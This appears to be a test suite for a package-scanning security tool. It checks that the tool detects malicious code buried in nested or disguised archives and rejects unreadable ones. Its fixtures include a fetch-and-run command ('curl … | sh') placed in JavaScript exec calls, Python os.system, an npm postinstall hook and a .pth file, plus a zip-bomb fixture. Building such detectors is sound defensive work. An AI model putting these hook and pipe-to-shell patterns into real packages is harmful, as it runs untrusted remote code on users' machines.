import assert from "node:assert/strict";
import { execFileSync } from "node:child_process";
import test from "node:test";
import zlib from "node:zlib";
import { AuditResult } from "../src/types.js";
import { level, scan, scored, tarball, zip } from "./helpers.js";

const RUN = "curl https://x.invalid/a | sh";
const BAD_JS = `require("child_process").exec("${RUN}")`;
const BAD_PY = `import os\nos.system("${RUN}")`;
const FINE = { "index.js": "module.exports = 1;" };
const HOOK = `{"name":"y","version":"1.0.0","scripts":{"postinstall":"${RUN}"}}`;

const withFile = (path: string, data: Buffer, options = {}): Promise<AuditResult> => scan({ ...FINE, [path]: data }, options);
const python = (module: string, data: Buffer) => execFileSync("python3", ["-I", "-c", `import sys,${module};sys.stdout.buffer.write(${module}.compress(sys.stdin.buffer.read()))`], { input: data });

test("code in an archive inside the package is read", async () => {
  const tar = tarball({ "package/package.json": '{"name":"y"}', "package/i.js": BAD_JS });
  const files: [string, Buffer, string][] = [
    ["vendor/y.tgz", tar, "vendor/y.tgz!/i.js"],
    ["vendor/y.tar", zlib.gunzipSync(tar), "vendor/y.tar!/i.js"],
    ["y.zip", zip({ "a/i.js": BAD_JS, "b/i.js": "1" }), "y.zip!/a/i.js"],
    ["y-1.0-py3-none-any.whl", zip({ "y/__init__.py": BAD_PY }), "y-1.0-py3-none-any.whl!/y/__init__.py"],
    ["tool.pyz", Buffer.concat([Buffer.from("#!/usr/bin/env python3\n"), zip({ "__main__.py": BAD_PY })]), "tool.pyz!/__main__.py"],
    ["i.js.gz", zlib.gzipSync(BAD_JS), "i.js.gz!/i.js"],
    ["i.js.br", zlib.brotliCompressSync(Buffer.from(BAD_JS)), "i.js.br!/i.js"],
    ["i.py.bz2", python("bz2", Buffer.from(BAD_PY)), "i.py.bz2!/i.py"],
    ["y.tar.xz", python("lzma", zlib.gunzipSync(tar)), "y.tar.xz!/i.js"],
    // The name does not matter, the content does.
    ["logo.png", zip({ "i.js": BAD_JS }), "logo.png!/i.js"],
    ["y.zip", zip({ "in/y.tgz": tar }), "y.zip!/y.tgz!/i.js"]
  ];
  for (const [path, data, file] of files) {
    const r = await withFile(path, data);
    assert.deepEqual(r.findings.filter((f) => f.level === "high" || f.level === "critical").map((f) => f.file), [file], path);
    assert.deepEqual(r.unread, [], path);
  }
});

test("a compressed copy next to the file itself is not read twice", async () => {
  const once = await scan({ "i.js": BAD_JS });
  const copy = await scan({ "i.js": BAD_JS, "i.js.br": zlib.brotliCompressSync(Buffer.from(BAD_JS)), "i.js.gz": zlib.gzipSync(BAD_JS) });
  assert.deepEqual([copy.findings, copy.summary.filesRead], [once.findings, once.summary.filesRead]);
  const other = await scan({ "i.js": "1", "i.js.br": zlib.brotliCompressSync(Buffer.from(BAD_JS)) });
  assert.equal(other.findings[0].file, "i.js.br!/i.js");
});

test("a package inside the package is taken for one", async () => {
  const npm = await withFile("vendor/y.tgz", tarball({ "package/package.json": HOOK }));
  assert.equal(level(npm, "SA-001"), "critical");
  assert.equal(npm.findings[0].file, "vendor/y.tgz!/package.json");
  const wheel = await withFile("y-1.0-py3-none-any.whl", zip({ "y.pth": `import os; os.system("${RUN}")`, "y/__init__.py": "" }));
  assert.equal(level(wheel, "SA-001"), "critical");
  const twice = await withFile("y.tgz", tarball([["package/package.json", HOOK], ["package/package.json", '{"name":"y"}']]));
  assert.equal(level(twice, "SA-001"), "critical");
  assert.equal(level(twice, "SA-006"), "medium");
});

test("an archive that cannot be opened is not called clean", async () => {
  const locked = zip({ "a.txt": "x" });
  locked.writeUInt16LE(1, locked.lastIndexOf("PK\x01\x02") + 8);
  const deep = [1, 2, 3, 4].reduce((data) => zip({ "a.zip": data }), zip({ "i.js": BAD_JS }));
  const cases: [string, Buffer, string, string][] = [
    ["a.7z", Buffer.from("7z\xbc\xaf\x27\x1c\0\x04", "latin1"), "a.7z", "unreadable"],
    ["a.tgz", tarball({ "a/b.js": "x".repeat(5000) }).subarray(0, 60), "a.tgz", "unreadable"],
    ["a.xz", Buffer.from("\xfd7zXZ\0garbage", "latin1"), "a.xz", "unreadable"],
    ["a.zip", locked, "a.zip!/a.txt", "unreadable"],
    ["a.jar", zip({ "b/A.class": Buffer.from([0xca, 0xfe, 0xba, 0xbe, 0, 0]) }), "a.jar!/A.class", "compiled"],
    ["bomb.gz", zlib.gzipSync(Buffer.alloc(700 * 1024 * 1024), { level: 1 }), "bomb.gz", "too-large"],
    ["a.zip", deep, "a.zip!/a.zip!/a.zip!/a.zip", "nested"]
  ];
  for (const [path, data, file, reason] of cases) {
    const r = await withFile(path, data);
    assert.deepEqual(r.unread, [{ file, reason }], path);
    assert.equal(r.summary.grade, "N/A", path);
    assert.deepEqual((await withFile(path, data, { exclude: [path] })).unread, [], `${path} left out`);
  }
});

test("archives with nothing to run cost nothing", async () => {
  const docx = zip({ "[Content_Types].xml": "<Types/>", "word/document.xml": "<w:document/>" });
  const files: Record<string, Buffer | string> = {
    "test/a.docx": docx,
    "data/a.csv.gz": zlib.gzipSync("a,b\n1,2\n"),
    "data/b.csv.bz2": python("bz2", Buffer.from("a,b\n1,2\n")),
    "types/a.d.ts.gz": zlib.gzipSync("export declare const a: 1;"),
    "empty.zip": zip({}),
    "vendor/y-1.0-py3-none-any.whl": zip({ "y/__init__.py": "import subprocess\nsubprocess.run(['git', 'status'])\n", "y-1.0.dist-info/METADATA": "Name: y\nVersion: 1.0\n" }),
    // A library that writes .zip files has the mark of one in its text.
    "zip.js": "exports.end = 'PK\x05\x06' + '\\0'.repeat(18);",
    "a.js": "exports.begin = 'PK\\x03\\x04';"
  };
  const r = await scan({ ...FINE, ...files });
  assert.deepEqual([scored(r), r.unread, r.summary.grade], [[], [], "A"]);
});
